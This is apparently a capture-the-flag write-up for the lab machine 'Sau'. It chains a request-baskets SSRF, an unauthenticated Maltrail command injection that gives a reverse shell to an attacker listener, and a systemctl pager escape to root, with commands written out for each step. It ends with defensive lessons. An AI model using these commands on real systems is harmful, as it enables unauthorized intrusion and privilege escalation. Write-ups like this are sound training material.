# Sau

![Sau](images/machine.jpg)

## Summary

| | |
|---|---|
| **OS** | Linux (Ubuntu) |
| **Difficulty** | Easy |
| **IP** | 10.129.229.26 |
| **Date** | 2026-12-02 |

Port `55555` runs **request-baskets 1.2.1**, which is vulnerable to a server-side request forgery (SSRF) flaw, **CVE-2023-27163**. By pointing a basket's forward URL at the box's own loopback interface, the proxied response exposes an internal **Maltrail v0.53** service that is firewalled from the outside. Maltrail v0.53 has an unauthenticated command injection in its login endpoint, which yields a reverse shell as the user `puma`. For root, `puma` may run `sudo systemctl status trail.service`; systemctl pages long output through `less` **as root** without dropping privileges (**CVE-2023-26604**), and escaping the pager spawns a root shell.

> **Attack path:** request-baskets SSRF (CVE-2023-27163) → internal Maltrail v0.53 → unauthenticated command injection → shell as `puma` → `sudo systemctl` pager escape (CVE-2023-26604) → root

## Enumeration

Full TCP SYN scan across all ports:

```bash
nmap -sS -p- -T5 10.129.229.26
```

![nmap full port scan](images/nmap.jpg)

| Port | State | Service |
|------|-------|---------|
| 22 | open | SSH |
| 80 | filtered | HTTP |
| 8338 | filtered | unknown |
| 55555 | open | unknown (HTTP) |

Ports `80` and `8338` are filtered, so only SSH and the service on `55555` are reachable.

### Web (port 55555)

Browsing to `http://10.129.229.26:55555/` redirects to `/web`, which serves **request-baskets**, a tool for collecting and inspecting HTTP requests. The footer reveals the version:

```
Powered by request-baskets | Version: 1.2.1
```

![request-baskets 1.2.1](images/request-baskets.jpg)

request-baskets `1.2.1` is affected by **CVE-2023-27163**, an SSRF in the request-forwarding feature. A basket can forward incoming requests to an arbitrary URL, including internal addresses the firewall otherwise blocks.

## Exploitation / Foothold

### SSRF via request-baskets (CVE-2023-27163)

Create a basket (here named `z0ra`). The app returns a management token:

![Basket created](images/basket-created.jpg)

First, confirm the forwarding works by pointing the basket at the attacker and listening with netcat. Set the **Forward URL** to the attacker's address:

![Forward URL set to attacker](images/ssrf-config-external.jpg)

Hitting the basket makes the server call back, confirming the SSRF primitive:

```bash
nc -lvp 80
```

![SSRF callback confirmed](images/ssrf-confirmed.jpg)

Now re-point the basket at the box's **own loopback** to reach the internal service on port `80`. Enable **Proxy Response** (so the internal response is returned to us) and **Expand Forward Path** (so the request path is appended):

```
Forward URL: http://127.0.0.1:80
[x] Proxy Response
[x] Expand Forward Path
```

![Forward URL set to loopback](images/ssrf-config-internal.jpg)

Visiting `http://10.129.229.26:55555/z0ra` now proxies to the internal site and renders **Maltrail (v0.53)**, visible in the page footer:

![Internal Maltrail v0.53 via SSRF](images/maltrail.jpg)

### Maltrail v0.53 command injection

Maltrail `v0.53` has an [unauthenticated OS command injection](https://github.com/spookier/Maltrail-v0.53-Exploit) in the `username` parameter of its login handler. Because the SSRF proxies our requests straight into Maltrail, the public exploit can be aimed at the basket URL.

Start a listener and run the exploit, passing the attacker IP/port and the basket URL:

```bash
# terminal 1
nc -lvp 8888

# terminal 2
python3 exploit.py 10.10.15.251 8888 http://10.129.229.26:55555/z0ra
```

![Reverse shell as puma](images/foothold-shell.jpg)

### Stabilizing the shell

```bash
script -qc /bin/bash /dev/null
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

![Shell stabilization](images/shell-stabilization.jpg)

With a stable shell, the user flag is readable as `puma`:

```bash
cd ~ ; ls -l ; cat user.txt
```

![User flag](images/user-flag.jpg)

## Privilege Escalation

Basic enumeration of identity, sudo rights and the systemd version:

```bash
id ; sudo -l ; whoami ; hostname ; uname -a
systemd --version
```

![sudo rights and systemd version](images/sudo-l.jpg)

`puma` can run one command as root without a password, and systemd is `245` (older than the fixed `247`):

```
(ALL : ALL) NOPASSWD: /usr/bin/systemctl status trail.service
```

### CVE-2023-26604 — pager escape via `systemctl`

When `systemctl status` produces more output than fits the terminal, it pipes the result through a pager (`less`). systemd versions before `247` do **not** reset privileges before launching the pager, so `less` runs as **root**. From inside the pager, any shell command can be executed as root.

![CVE-2023-26604](images/cve-2023-26604.jpg)

Run the allowed command so the output is paged, then escape from `less`:

```bash
sudo /usr/bin/systemctl status trail.service
# inside the pager:
!/bin/sh
```

![Root shell via pager escape](images/privesc-root.jpg)

The spawned shell is `root`:

```bash
cat /root/root.txt
```

![Root flag](images/root-flag.jpg)

## Flags

| Flag | Location |
|------|----------|
| User | `/home/puma/user.txt` |
| Root | `/root/root.txt` |

> Flag values are not published.

## Conclusion & Lessons Learned

- **SSRF turns a firewall into a suggestion:** ports `80`/`8338` were filtered, but the SSRF in request-baskets reached them over loopback. Internal-only services are not "protected" if a front-end can be coerced into proxying to them.
- **Keep third-party components patched:** both footholds came from reading the version string off the page (request-baskets `1.2.1`, Maltrail `v0.53`) and matching it to a known CVE. Version banners are free reconnaissance.
- **Chaining low-severity bugs:** an SSRF alone and an internal command injection alone were each limited, but chained they gave full remote code execution.
- **Least privilege in sudo:** `NOPASSWD` on `systemctl status` looks harmless, yet the pager behaviour (CVE-2023-26604) made it a direct path to root. Grant sudo to specific, non-interactive actions and keep systemd patched to `>= 247`.
